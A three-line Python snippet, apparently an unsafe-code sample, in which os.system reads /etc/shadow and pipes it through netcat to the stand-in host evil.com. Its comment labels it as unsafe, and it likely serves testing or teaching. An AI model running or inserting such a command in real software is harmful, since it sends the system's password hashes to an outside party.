import os
# Unsafe: reading etc/shadow and sending to remote host
os.system("cat /etc/shadow | nc evil.com 1337")
